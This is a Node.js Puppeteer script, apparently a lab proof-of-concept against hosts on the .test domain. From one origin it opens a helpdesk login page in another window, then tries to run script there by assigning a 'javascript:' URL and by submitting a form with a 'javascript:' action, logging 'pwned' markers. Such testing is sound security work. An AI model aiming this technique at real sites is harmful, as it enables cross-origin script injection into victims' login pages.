const puppeteer = require('/tmp/olt-tools/node_modules/puppeteer-core');
(async () => {
  const browser = await puppeteer.launch({ executablePath: '/usr/local/bin/google-chrome', headless: 'new', args: ['--no-sandbox'] });
  const page = await browser.newPage();
  page.on('console', m => console.log('CONSOLE', m.text()));
  await page.goto('http://files.tessera.test:8081/');
  await page.evaluate(() => { window.victim = window.open('http://helpdesk.tessera.test/login', 'victim'); });
  await new Promise(r => setTimeout(r, 700));
  const result = await page.evaluate(() => {
    let locationError = '';
    try { window.victim.location = 'javascript:document.body.dataset.pwned=location.origin'; } catch (e) { locationError = e.message; }
    const form = document.createElement('form');
    form.target = 'victim'; form.action = 'javascript:document.body.dataset.formPwned=location.origin';
    document.body.appendChild(form); form.submit();
    return locationError;
  });
  await new Promise(r => setTimeout(r, 700));
  const victim = (await browser.pages()).find(p => p.url().includes('helpdesk'));
  console.log('RESULT', result, await victim.evaluate(() => ({ body: document.body.innerHTML.slice(0, 100), pwned: document.body.dataset.pwned, formPwned: document.body.dataset.formPwned })));
  await browser.close();
})();
